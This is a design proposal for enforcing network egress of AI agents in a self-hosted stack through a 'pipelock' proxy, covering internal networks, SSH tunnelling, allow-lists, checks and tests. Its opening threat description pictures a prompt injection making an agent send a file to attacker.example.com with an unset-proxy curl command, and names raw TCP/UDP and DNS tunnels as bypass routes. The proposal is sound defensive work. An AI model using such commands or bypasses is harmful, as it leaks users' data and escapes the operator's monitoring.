# Proposal

## Why

Pipelock is advisory for agents: the app-server's network namespace (letta-code, the agents' shells, the BFF, channel-gateway) has a direct route out, and the proxy is only an environment variable. One injection is enough for `env -u HTTPS_PROXY curl -d @file https://attacker.example.com`, raw TCP or UDP, or a DNS tunnel, and none of it leaves a record (SEC-003, High, the audit's main loss path). The browser's engine already shows the fix that works here: an internal network whose only way out is pipelock. This change gives the agents the same rule, without taking away what people use: web access, model calls, local and LAN model servers, git over SSH and SSH to machines the operator names.

## What Changes

- **BREAKING (with the `lollo-pipelock` profile):** the profile now means *enforced*. The app-server's namespace leaves the stack's `default` network for two internal networks: `agents` (the services agents call, and `lollo-pipelock`) and `lettuce-ingress` (only `cloudflared` and the app-server). `lollo-pipelock` is its only way out. Processes that ignore the proxy variables get no route and no external DNS answers. Without the profile, nothing changes.
- The browser gets its own pipelock, `lollo-browser-pipelock`, behind the `lollo-browser` profile, the engine's only way out as before. `lollo-pipelock` becomes the agents' instance. `HTTPS_PROXY`, the `fetching-web-pages` skill and the existing receipt chain stay as they are. Each instance gets its own policy: the browser's never gets an exception for private addresses.
- **BREAKING:** `PIPELOCK_DIRECT` (in `config.env` and per stack) stops bypassing the proxy. Its entries become destinations the agents' pipelock may reach although they are private: host names, `.domain` suffixes, IP addresses and, new, CIDR ranges. `host.docker.internal` stays allowed by default. Ports in entries are still accepted but no longer limit anything. Agents that reach LAN machines today without a list need them listed.
- SSH keeps working with no change in how people or agents use it. A read-only `ssh_config.d` drop-in in the app-server sends every SSH connection through `lollo-pipelock` with a CONNECT tunnel (the image's OpenBSD `nc`). `git push` over SSH, SSH to public hosts, and SSH to listed LAN machines work. Each connection leaves a receipt with its destination and byte count.
- The BFF and channel-gateway get the proxy variables too. Bun (the BFF) follows them with no other setting, `web-push` included. This extends the written overlay exception of `pipelock-proxy.yml`.
- News Radar fetches through `lollo-pipelock` with the profile, in place of its own direct connection (`trust_env=False`), keeping its robots.txt, spacing and size rules.
- **BREAKING:** the `telegram` profile and `lollo-pipelock` together are refused by `profiles` and `up` until letta-code's Telegram client follows the proxy. The BFF's remote pi worker cannot connect under enforcement until Lettuce's BFF image ships a CONNECT-capable `nc`. Both are documented and tracked in a GitHub issue in lollo-rozzo, and named as upstream fixes.
- `lolloctl check` holds the topology: the app-server's networks, both networks internal, who may join them, the proxy variables on the namespace's three containers, the SSH drop-in, and each pipelock's role. `status` says when the agents' pipelock is not running, since nothing leaves the stack then.
- `receipts`, `backup` and `restore` handle the browser's own receipt chain beside the agents' chain.
- Docs stop calling pipelock advisory for agents: it is their only way out, records every exit, and checks hosts only (no TLS interception).

Out of scope, recorded for later changes: a per-stack strict allow-list or an "ask the person" mode; upload byte budgets (pipelock Community has none; its receipts' byte counts keep a later report possible); a broker that keeps provider keys out of the app-server; the network split with caller identity (audit L1); the code editor's shell, which keeps its direct way out.

## Capabilities

### New Capabilities

- `stack/agent-egress`: how traffic leaves a stack's agents: the enforced route through the agents' pipelock, the private destinations an operator allows, SSH through the proxy, the proxy on the namespace's other containers and on News Radar, what is refused while upstream lacks proxy support, and the checks that hold it.

### Modified Capabilities

- `browser/isolation`: the engine's only way out becomes the browser's own pipelock, `lollo-browser-pipelock`, which never gets an exception for private addresses; its deny list and the check name that instance.

## Impact

- **Code:** `lib/common.sh` (`compose_env`, `pipelock_direct`, `profile_unmet`, `check_stack`, `check_pipelock`, `check_browser`, the doc-tools check), `lolloctl` (`status`, `receipts`, `backup`, `restore`), `compose/pipelock.yml`, `compose/pipelock-proxy.yml`, `compose/browser.yml`, `compose/doc-tools.yml`, a new overlay for the networks, `pipelock/entrypoint.sh` and its config, `news-radar/` (the fetcher's transport and settings), `agent-skills/fetching-web-pages`.
- **Tests:** `tests/run.sh` (`test_check_*`, `test_compose_env_*`, `test_profiles_*`, `test_pipelock_direct_*`, receipts and backup cases), `tests/run-pipelock.sh` (both roles), a new Docker acceptance run for the agents' egress (with its CI job), `tests/run-browser-acceptance.sh`, News Radar's pytest suite.
- **Docs:** `docs/egress-firewall.md` and its diagram, `pipelock/README.md`, `compose/README.md` (overlay exceptions), `browser/README.md`, `news-radar/README.md`, `ARCHITECTURE.md`, `docs/architecture.md`, `lollo-rozzo-overview`, `CONTRIBUTING.md` (`check_stack` rules, upstream seams, the upgrade checklist), `config.env.example`, `CLAUDE.md` directives.
- **Behaviour:** with the profile, the upgrade recreates the app-server's namespace, pipelock, the browser's services and the sidecars that join `agents`; the vault locks once. If the agents' pipelock is down, nothing leaves the stack, model calls included. One more container per stack with the browser.
- **Upstream:** no change to Lettuce. Two fixes fit upstream and are only named: `netcat-openbsd` in Lettuce's BFF image (remote pi), and a proxy agent for letta-code's Telegram client.
